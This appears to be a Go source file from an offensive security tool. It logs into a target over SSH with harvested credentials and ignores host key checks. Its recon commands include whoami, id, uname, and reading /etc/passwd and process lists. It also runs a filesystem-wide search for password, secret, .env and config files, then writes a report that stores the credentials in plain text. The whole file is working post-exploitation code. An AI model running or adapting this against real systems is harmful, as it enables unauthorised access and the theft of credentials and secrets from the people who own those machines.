package worker

import (
	"context"
	"fmt"
	"io"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

// sshExecResult contains the results of an SSH exploitation attempt
type sshExecResult struct {
	Success      bool
	Server       string
	User         string
	Password     string
	Commands     []string
	CommandOutput []string
	SystemInfo   map[string]string
	FilesFound   []string
	Error        string
	StartedAt    time.Time
	CompletedAt  time.Time
}

// runSSHExec attempts to connect via SSH using discovered credentials
// and execute commands to demonstrate access.
func runSSHExec(ctx context.Context, target, user, pass string) *sshExecResult {
	result := &sshExecResult{
		Server:     target,
		User:       user,
		Password:   pass,
		StartedAt:  time.Now(),
		SystemInfo: make(map[string]string),
	}

	defer func() {
		result.CompletedAt = time.Now()
	}()

	// SSH client configuration
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         10 * time.Second,
	}

	// Connect to SSH server
	conn, err := ssh.Dial("tcp", target+":22", cfg)
	if err != nil {
		result.Error = fmt.Sprintf("SSH connection failed: %v", err)
		return result
	}
	defer conn.Close()

	// Connection succeeded
	result.Success = true

	// Create a session
	session, err := conn.NewSession()
	if err != nil {
		result.Error = fmt.Sprintf("Failed to create SSH session: %v", err)
		return result
	}
	defer session.Close()

	// Set up pipes for stdout and stderr
	stdoutPipe, err := session.StdoutPipe()
	if err != nil {
		result.Error = fmt.Sprintf("Failed to setup stdout pipe: %v", err)
		return result
	}
	stderrPipe, err := session.StderrPipe()
	if err != nil {
		result.Error = fmt.Sprintf("Failed to setup stderr pipe: %v", err)
		return result
	}

	// Start the session
	if err := session.Start("whoami && hostname && uname -a && id"); err != nil {
		result.Error = fmt.Sprintf("Failed to start session: %v", err)
		return result
	}

	// Read output
	output := readOutput(stdoutPipe, stderrPipe)
	result.CommandOutput = append(result.CommandOutput, output)
	result.Commands = append(result.Commands, "whoami && hostname && uname -a && id")

	// Parse system info from output
	parseSystemInfo(output, result)

	// Execute more commands to gather information
	commands := []string{
		"ls -la /",
		"ls -la /home/",
		"cat /etc/passwd | head -20",
		"ps aux | head -20",
		"df -h",
	}

	for _, cmd := range commands {
		if ctx.Err() != nil {
			break
		}
		result.Commands = append(result.Commands, cmd)
		
		session2, err := conn.NewSession()
		if err != nil {
			continue
		}
		stdout2, _ := session2.StdoutPipe()
		stderr2, _ := session2.StderrPipe()
		if err := session2.Start(cmd); err != nil {
			session2.Close()
			continue
		}
		output := readOutput(stdout2, stderr2)
		result.CommandOutput = append(result.CommandOutput, output)
		session2.Close()
	}

	// Try to find interesting files
	fileCmd := "find / -name '*.conf' -o -name '*.cfg' -o -name '*.env' -o -name '*password*' -o -name '*secret*' 2>/dev/null | head -20"
	result.Commands = append(result.Commands, fileCmd)
	session3, _ := conn.NewSession()
	stdout3, _ := session3.StdoutPipe()
	stderr3, _ := session3.StderrPipe()
	if err := session3.Start(fileCmd); err == nil {
		output := readOutput(stdout3, stderr3)
		result.CommandOutput = append(result.CommandOutput, output)
		// Parse files from output
		result.FilesFound = parseFilesFromOutput(output)
	}
	session3.Close()

	return result
}

// readOutput reads from stdout and stderr pipes
func readOutput(stdout, stderr io.Reader) string {
	var output strings.Builder
	
	// Read from stdout
	buf := make([]byte, 4096)
	for {
		n, err := stdout.Read(buf)
		if err != nil && n == 0 {
			break
		}
		if n > 0 {
			output.Write(buf[:n])
		}
	}
	
	// Read from stderr
	for {
		n, err := stderr.Read(buf)
		if err != nil && n == 0 {
			break
		}
		if n > 0 {
			output.Write(buf[:n])
		}
	}
	
	return strings.TrimSpace(output.String())
}

// parseSystemInfo extracts system information from command output
func parseSystemInfo(output string, result *sshExecResult) {
	lines := strings.Split(output, "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if strings.Contains(line, "hostname") {
			result.SystemInfo["hostname"] = line
		} else if strings.Contains(line, "uname") {
			result.SystemInfo["kernel"] = line
		} else if strings.Contains(line, "uid=") {
			result.SystemInfo["user_info"] = line
		}
	}
}

// parseFilesFromOutput extracts file paths from find command output
func parseFilesFromOutput(output string) []string {
	var files []string
	lines := strings.Split(output, "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "find:") {
			files = append(files, line)
		}
	}
	return files
}

// formatSSHExecOutput formats the SSH execution result for storage
func formatSSHExecOutput(result *sshExecResult) string {
	if !result.Success {
		return fmt.Sprintf("SSH exploitation failed for %s: %s", result.Server, result.Error)
	}

	var b strings.Builder
	b.WriteString(fmt.Sprintf("=== SSH Exploitation Successful ===\n"))
	b.WriteString(fmt.Sprintf("Server: %s\n", result.Server))
	b.WriteString(fmt.Sprintf("Credentials: %s:%s\n", result.User, result.Password))
	b.WriteString("\n")

	b.WriteString("System Information:\n")
	for k, v := range result.SystemInfo {
		b.WriteString(fmt.Sprintf("  %s: %s\n", k, v))
	}

	if len(result.FilesFound) > 0 {
		b.WriteString("\nInteresting Files Found:\n")
		for _, f := range result.FilesFound {
			b.WriteString(fmt.Sprintf("  - %s\n", f))
		}
	}

	b.WriteString("\nCommands Executed:\n")
	for i, cmd := range result.Commands {
		b.WriteString(fmt.Sprintf("  %d. %s\n", i+1, cmd))
	}

	b.WriteString("\nOutput:\n")
	for i, output := range result.CommandOutput {
		if output != "" {
			b.WriteString(fmt.Sprintf("--- Command %d Output ---\n%s\n\n", i+1, output))
		}
	}

	b.WriteString(fmt.Sprintf("Completed in %v\n", result.CompletedAt.Sub(result.StartedAt)))
	return b.String()
}
